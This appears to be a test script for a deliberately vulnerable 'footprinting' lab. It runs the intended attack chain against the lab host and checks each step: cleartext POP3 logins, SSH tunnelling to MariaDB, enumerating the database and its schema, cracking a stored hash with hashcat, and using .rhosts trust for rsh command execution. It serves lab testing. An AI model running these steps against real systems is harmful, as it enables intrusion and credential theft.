pop3_capability="$(printf 'CAPA\r\nQUIT\r\n' | nc -w 3 "$HOST" 110 | tr -d '\r')"
if ! grep -Fxq '+OK' <<<"$pop3_capability" || ! grep -Fxq 'USER' <<<"$pop3_capability"; then
  printf 'POP3 CAPA did not return the expected positive response and USER capability:\n%s\n' "$pop3_capability" >&2
  exit 1
fi
if grep -Eiq '(^|[[:space:]])STLS([[:space:]]|$)' <<<"$pop3_capability"; then
  printf 'POP3 unexpectedly advertises STLS:\n%s\n' "$pop3_capability" >&2
  exit 1
fi
echo "PASS POP3: STLS is not advertised"

pop3_stls_probe="$(printf 'STLS\r\nUSER admin\r\nPASS password\r\nSTAT\r\nQUIT\r\n' | nc -w 3 "$HOST" 110 | tr -d '\r')"
if ! grep -Eiq '^-ERR([[:space:]]|$)' <<<"$pop3_stls_probe"; then
  printf 'POP3 STLS command was not rejected:\n%s\n' "$pop3_stls_probe" >&2
  exit 1
fi
if ! grep -Eiq '^\+OK Logged in' <<<"$pop3_stls_probe"; then
  printf 'POP3 cleartext USER/PASS did not succeed after STLS rejection:\n%s\n' "$pop3_stls_probe" >&2
  exit 1
fi
if ! grep -Eq '^\+OK 2 [0-9]+' <<<"$pop3_stls_probe"; then
  printf 'POP3 STAT did not report the two mailbox messages after STLS rejection:\n%s\n' "$pop3_stls_probe" >&2
  exit 1
fi
echo "PASS POP3: STLS command rejected and cleartext USER/PASS remains accepted"

pop3_output="$(curl --silent --show-error --user 'admin:password' "pop3://$HOST/1")"
if ! grep -Fq "$POP3_FLAG" <<<"$pop3_output"; then
  printf 'POP3 first message retrieval did not expose expected marker. Response:\n%s\n' "$pop3_output" >&2
  exit 1
fi
pop3_session="$(printf 'USER admin\r\nPASS password\r\nSTAT\r\nLIST\r\nUIDL\r\nRETR 1\r\nRETR 2\r\nQUIT\r\n' | nc -w 3 "$HOST" 110)"
if ! grep -Fq '+OK 2 ' <<<"$pop3_session"; then
  printf 'POP3 STAT did not report two mailbox messages. Response:\n%s\n' "$pop3_session" >&2
  exit 1
fi
grep -Fq "$POP3_FLAG" <<<"$pop3_session"
grep -Fq "$POP3_PRIVATE_FLAG" <<<"$pop3_session"
echo "PASS POP3: STAT/LIST/UIDL and retrieval of both messages"

if nc -z -w 2 "$HOST" 3306; then
  echo "MariaDB TCP/3306 is unexpectedly reachable directly from the attacker network." >&2
  exit 1
fi
if mariadb --connect-timeout=2 --protocol=tcp -h "$HOST" -P 3306 -u mysql -p"$MYSQL_PASS" -e 'SELECT 1' >"$tmp/mariadb-direct.log" 2>&1; then
  echo "MariaDB accepted a direct attacker-network connection." >&2
  exit 1
fi
echo "PASS MariaDB: direct TCP/3306 access is blocked"

SSH_LOCAL_PORT=13306
if nc -z -w 1 127.0.0.1 "$SSH_LOCAL_PORT"; then
  echo "The selected local SSH forwarding port is already in use." >&2
  exit 1
fi
ssh -i "$matching_key" -N -L "127.0.0.1:$SSH_LOCAL_PORT:127.0.0.1:3306" \
  -o ExitOnForwardFailure=yes -o IdentitiesOnly=yes -o IdentityAgent=none \
  -o StrictHostKeyChecking=yes -o UserKnownHostsFile="$tmp/ssh-known_hosts" \
  -o ServerAliveInterval=5 -o ServerAliveCountMax=2 "test@$HOST" \
  >"$tmp/ssh-tunnel.log" 2>&1 &
ssh_tunnel_pid=$!
tunnel_ready=no
for attempt in $(seq 1 30); do
  if nc -z -w 1 127.0.0.1 "$SSH_LOCAL_PORT"; then
    tunnel_ready=yes
    break
  fi
  if ! kill -0 "$ssh_tunnel_pid" 2>/dev/null; then
    break
  fi
  sleep 0.2
done
if [ "$tunnel_ready" != yes ]; then
  printf 'SSH local port forwarding did not become ready:\n%s\n' "$(cat "$tmp/ssh-tunnel.log")" >&2
  exit 1
fi
echo "PASS SSH: local forwarding reaches the target loopback database"

mysql_version="$(mariadb --connect-timeout=3 --protocol=tcp -h 127.0.0.1 -P "$SSH_LOCAL_PORT" -u mysql -p"$MYSQL_PASS" --batch --skip-column-names -e 'SELECT VERSION()')"
if ! grep -qi 'MariaDB' <<<"$mysql_version"; then
  printf 'Expected MariaDB version string. Received: %s\n' "$mysql_version" >&2
  exit 1
fi
echo "PASS MariaDB: engine and version identification"

mysql_databases="$(mariadb --connect-timeout=3 --protocol=tcp -h 127.0.0.1 -P "$SSH_LOCAL_PORT" -u mysql -p"$MYSQL_PASS" --batch --skip-column-names -e 'SHOW DATABASES')"
grep -Fxq 'footprinting' <<<"$mysql_databases"
if grep -Fxq 'finance' <<<"$mysql_databases"; then
  echo "Low-privilege MariaDB account unexpectedly lists finance database." >&2
  exit 1
fi
echo "PASS MariaDB: database enumeration and visibility boundary"

mysql_tables="$(mariadb --connect-timeout=3 --protocol=tcp -h 127.0.0.1 -P "$SSH_LOCAL_PORT" -u mysql -p"$MYSQL_PASS" --batch --skip-column-names -e 'SHOW TABLES FROM footprinting')"
grep -Fxq 'app_config' <<<"$mysql_tables"
grep -Fxq 'audit_marker' <<<"$mysql_tables"
echo "PASS MariaDB: schema table enumeration"

mysql_columns="$(mariadb --connect-timeout=3 --protocol=tcp -h 127.0.0.1 -P "$SSH_LOCAL_PORT" -u mysql -p"$MYSQL_PASS" --batch --skip-column-names -e "SELECT COLUMN_NAME FROM information_schema.columns WHERE table_schema='footprinting' AND table_name='app_config' ORDER BY ORDINAL_POSITION")"
grep -Fxq 'config_key' <<<"$mysql_columns"
grep -Fxq 'config_value' <<<"$mysql_columns"
echo "PASS MariaDB: information_schema column enumeration"

mysql_output="$(mariadb --connect-timeout=3 --protocol=tcp -h 127.0.0.1 -P "$SSH_LOCAL_PORT" -u mysql -p"$MYSQL_PASS" --batch --skip-column-names -e 'SELECT marker FROM footprinting.audit_marker')"
grep -Fxq "$MYSQL_FLAG" <<<"$mysql_output"
echo "PASS MariaDB: public audit record retrieval"

mysql_hash="$(mariadb --connect-timeout=3 --protocol=tcp -h 127.0.0.1 -P "$SSH_LOCAL_PORT" -u mysql -p"$MYSQL_PASS" --batch --skip-column-names -e "SELECT config_value FROM footprinting.app_config WHERE config_key='finance_password_hash'")"
printf '%s\n' "${mysql_hash#\*}" > "$tmp/mariadb-native.hash"
if [ "${mysql_hash:0:1}" != "*" ] || [ "${#mysql_hash}" -ne 41 ]; then
  printf 'Unexpected MySQL native password hash format: %s\n' "$mysql_hash" >&2
  exit 1
fi
hashcat -m 300 -a 0 "$tmp/mariadb-native.hash" /usr/local/share/footprinting-ftp-wordlist.txt --potfile-path="$tmp/mariadb-hashcat.pot" --outfile="$tmp/mariadb-hashcat-cracked.txt" --quiet >"$tmp/mariadb-hashcat.log" 2>&1 || true
if ! grep -Fq 'password' "$tmp/mariadb-hashcat-cracked.txt" 2>/dev/null; then
  printf 'Hashcat did not recover the MariaDB native password. Output:\n%s\n' "$(cat "$tmp/mariadb-hashcat.log")" >&2
  exit 1
fi
echo "PASS MariaDB: native password hash mode 300 recovery"

mysql_service_user="$(mariadb --connect-timeout=3 --protocol=tcp -h 127.0.0.1 -P "$SSH_LOCAL_PORT" -u mysql -p"$MYSQL_PASS" --batch --skip-column-names -e "SELECT config_value FROM footprinting.app_config WHERE config_key='finance_user'")"
grep -Fxq 'finance_ro' <<<"$mysql_service_user"
if mariadb --connect-timeout=3 --protocol=tcp -h 127.0.0.1 -P "$SSH_LOCAL_PORT" -u mysql -p"$MYSQL_PASS" --batch --skip-column-names -e 'SELECT marker FROM finance.audit_archive' >"$tmp/mariadb-denied.log" 2>&1; then
  echo "Low-privilege MariaDB account unexpectedly reads finance archive." >&2
  exit 1
fi
echo "PASS MariaDB: low-privilege account denied on finance database"

mysql_private="$(mariadb --connect-timeout=3 --protocol=tcp -h 127.0.0.1 -P "$SSH_LOCAL_PORT" -u finance_ro -p"$MYSQL_PASS" --batch --skip-column-names -D finance -e 'SELECT marker FROM audit_archive')"
grep -Fxq "$MYSQL_PRIVATE_FLAG" <<<"$mysql_private"
if mariadb --connect-timeout=3 --protocol=tcp -h 127.0.0.1 -P "$SSH_LOCAL_PORT" -u finance_ro -p"$MYSQL_PASS" -D finance -e "INSERT INTO audit_archive (id, marker) VALUES (2, 'write-check')" >"$tmp/mariadb-write.log" 2>&1; then
  echo "Finance read-only account unexpectedly permits INSERT." >&2
  exit 1
fi
echo "PASS MariaDB: recovered account reads private archive and cannot write"

SSH_BLOCKED_PORT=13307
ssh -vv -i "$matching_key" -N -L "127.0.0.1:$SSH_BLOCKED_PORT:127.0.0.1:25" \
  -o ExitOnForwardFailure=yes -o IdentitiesOnly=yes -o IdentityAgent=none \
  -o StrictHostKeyChecking=yes -o UserKnownHostsFile="$tmp/ssh-known_hosts" \
  "test@$HOST" >"$tmp/ssh-blocked-tunnel.log" 2>&1 &
ssh_blocked_tunnel_pid=$!
blocked_tunnel_ready=no
for attempt in $(seq 1 30); do
  if nc -z -w 1 127.0.0.1 "$SSH_BLOCKED_PORT"; then
    blocked_tunnel_ready=yes
    break
  fi
  if ! kill -0 "$ssh_blocked_tunnel_pid" 2>/dev/null; then
    break
  fi
  sleep 0.2
done
if [ "$blocked_tunnel_ready" != yes ]; then
  printf 'SSH restricted-forward listener did not become ready:\n%s\n' "$(cat "$tmp/ssh-blocked-tunnel.log")" >&2
  exit 1
fi
nc -w 2 127.0.0.1 "$SSH_BLOCKED_PORT" < /dev/null >/dev/null 2>&1 || true
sleep 0.2
if ! grep -Fq 'administratively prohibited' "$tmp/ssh-blocked-tunnel.log"; then
  printf 'SSH PermitOpen did not reject the unauthorized target:\n%s\n' "$(cat "$tmp/ssh-blocked-tunnel.log")" >&2
  exit 1
fi
kill "$ssh_blocked_tunnel_pid" 2>/dev/null || true
wait "$ssh_blocked_tunnel_pid" 2>/dev/null || true
ssh_blocked_tunnel_pid=''
echo "PASS SSH: PermitOpen rejects forwarding to unauthorized loopback ports"

kill "$ssh_tunnel_pid" 2>/dev/null || true
wait "$ssh_tunnel_pid" 2>/dev/null || true
ssh_tunnel_pid=''
if nc -z -w 1 127.0.0.1 "$SSH_LOCAL_PORT"; then
  echo "SSH local forwarding listener remained open after the tunnel exited." >&2
  exit 1
fi
echo "PASS SSH: local forwarding listener closes with the SSH session"

r_services_scan="$(nmap -Pn -n -sV --version-light -p 512,513,514 "$HOST")"
printf '%s\n' "$r_services_scan"
for port in 512 513 514; do
  grep -Eq "^[[:space:]]*$port/tcp[[:space:]]+open" <<<"$r_services_scan"
done
echo "PASS R-Services: rexec, rlogin and rsh ports are reachable"

rsh_output="$(rsh-redone-rsh -l support "$HOST" 'cat rsh-note.txt')"
grep -Fxq "RSH trust marker: $RSH_FLAG" <<<"$rsh_output"
echo "PASS RSH: .rhosts trust and remote command execution"

rlogin_output="$(HOST="$HOST" RSH_FLAG="$RSH_FLAG" expect <<'EXPECT'
set timeout 12
log_user 1
spawn rsh-redone-rlogin -l support $env(HOST)
expect -re {support@.*\$ }
send "cat rsh-note.txt\r"
expect -exact "RSH trust marker: $env(RSH_FLAG)"
send "exit\r"
expect eof
EXPECT
)"
echo "PASS Rlogin: .rhosts trust and interactive remote login"

python3 - "$HOST" <<'PY'
import socket
import sys

host = sys.argv[1]
payload = b"0\0support\0wrongpass\0id\0"
chunks = []
with socket.create_connection((host, 512), timeout=4) as client:
    client.settimeout(4)
    client.sendall(payload)
    client.shutdown(socket.SHUT_WR)
    while True:
        try:
            part = client.recv(4096)
        except socket.timeout:
            break
        except ConnectionResetError:
            break
        if not part:
            break
        chunks.append(part)
response = b"".join(chunks)
if response[:1] == b"\0":
    print("Rexec returned the success marker for an invalid password.", file=sys.stderr)
    print(repr(response), file=sys.stderr)
    raise SystemExit(1)
if response and response[:1] != b"\1":
    print("Rexec returned an unexpected response for an invalid password.", file=sys.stderr)
    print(repr(response), file=sys.stderr)
    raise SystemExit(1)
print("PASS Rexec: invalid password is rejected without a success marker")
PY

echo "FOOTPRINTING_CORE_SERVICE_E2E=PASS"
